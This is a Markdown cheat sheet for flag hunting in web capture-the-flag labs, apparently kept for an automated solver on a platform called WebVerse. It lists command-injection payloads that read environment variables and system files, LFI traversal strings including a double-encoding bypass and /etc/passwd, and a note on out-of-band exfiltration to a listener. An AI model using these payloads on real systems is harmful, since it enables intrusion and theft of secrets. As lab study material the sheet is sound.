# Flag hunting — where the flag lives & how to grab it

## Priority order
1. **In-app text**: admin/staff panels, responses, HTML comments, headers, cookies, JS vars.
   Common labels that held the flag: "reconciliation reference", "daily signing key",
   "signing reference", "Internal SKU", "Internal reconciliation reference".
   - **HTTP headers**: `curl -sD - -o /dev/null "$URL/status"` (e.g. header-hunt).
   - **HTML comments / dev TODO in source**: `curl -s "$URL/" | grep -i '<!--'` (e.g. marginalia).
   - **Response body of a 302/error** (not just the Location): e.g. `redirect-run` debug comment.
   - **Public "hidden" files/routes**: e.g. `/members-only-2026` (e.g. occultation).
2. **Environment** (via RCE/SSRF/LFI): `env`, `/proc/self/environ`, `/proc/1/environ`.
3. **Files** (via LFI/RCE): `/flag`, `/flag.txt`, `/etc/flag`, `/etc/flag.txt`, `/var/www/flag*`, `/opt/flag*`.
4. **Database** (via SQLi/NoSQLi): search columns for a `flag%`/`secret`/`notes` value.
5. **OOB** (SSRF/XXE): exfiltrate to your listener.

## Discovery commands (after any read primitive)
```
# RCE (webshell / cmdi)
?c=env | grep -i flag
?c=ls -la / ; cat /flag* /etc/flag* 2>/dev/null
?c=cat /proc/self/environ | tr '\0' '\n' | grep -i flag
?c=grep -rIl "FLAG{" / 2>/dev/null | head
?c=find / -maxdepth 4 -iname '*flag*' 2>/dev/null
# grep for the flag format directly (adapt prefix):
?c=grep -roE "[A-Z]+\\{[0-9a-f]{16,64}\\}" /var/www /etc /opt /srv /app / 2>/dev/null | head
```
```
# LFI
?file=/flag.txt   ?file=../../../../etc/passwd
?file=%252e%252e%252fflag.txt     # if double-decoded filter
?file=/proc/self/environ
```

## Recognize the flag
- Format examples: `WEBVERSE{32hex}` (WebVerse), `FLAG{...}`, `CTF{...}`, `HTB{...}`.
- Read the platform UI placeholder (e.g. `PLACEHOLDER{...}`) to confirm the exact prefix.
- Beware decoys (md5 hashes, IDs); the real one matches the platform prefix and is accepted on submit.

## Submit & record
```
# submit (WebVerse example): POST /api/challenges/<slug>/submit-flag  {"flag":"..."}
# record append-only jsonl: {"slug","flag","correct":true,"xp","where","notes"}
```
Always confirm `correct:true` before stopping the instance.
